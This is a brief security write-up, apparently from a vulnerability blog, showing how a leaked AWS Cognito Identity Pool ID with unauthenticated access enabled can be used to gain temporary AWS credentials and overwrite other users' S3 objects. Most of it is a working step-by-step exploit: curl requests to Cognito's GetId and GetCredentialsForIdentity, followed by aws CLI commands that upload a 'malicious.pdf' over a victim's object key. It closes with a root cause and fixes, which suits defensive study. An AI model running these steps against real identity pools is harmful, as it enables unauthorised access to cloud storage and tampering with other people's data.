---
title: "What Can You Do With a Leaked Cognito Identity Pool ID?"
date: 2026-12-27
source: "https://hackt.us/what-can-you-do-with-a-leaked-cognito-identity-pool-id"
vuln: cloud-iam
tags: [aws, cognito, iam, s3, cloud]
---

# What Can You Do With a Leaked Cognito Identity Pool ID?

Precondition: public leak of an AWS Cognito Identity Pool ID (config endpoint, JS bundle, mobile app) and unauthenticated identities enabled.
Look for config fields such as `identity_pool`, bucket name and region.

1. Obtain an identity:
```bash
curl -X POST "https://cognito-identity.<region>.amazonaws.com/" \
  -H "Content-Type: application/x-amz-json-1.1" \
  -H "X-Amz-Target: AWSCognitoIdentityService.GetId" \
  -d '{"IdentityPoolId":"<region>:<pool-uuid>"}'
```
2. Exchange `IdentityId` for temporary credentials:
```bash
curl -X POST "https://cognito-identity.<region>.amazonaws.com/" \
  -H "Content-Type: application/x-amz-json-1.1" \
  -H "X-Amz-Target: AWSCognitoIdentityService.GetCredentialsForIdentity" \
  -d '{"IdentityId":"<identity-id>"}'
```
3. Identify the role and test S3: `aws sts get-caller-identity`, then `aws s3 cp test.txt s3://<bucket>/security-test.txt`.
4. Prove cross-user impact: upload with Account A, then overwrite Account A's object using unauthenticated credentials: `aws s3 cp malicious.pdf s3://<bucket>/<victim_object_key>`.

Root cause: over-permissive IAM on the unauthenticated role (`s3:PutObject` on `bucket/*`). Fix: remove pool IDs from public responses, scope IAM to per-user prefixes, enforce server-side ownership checks.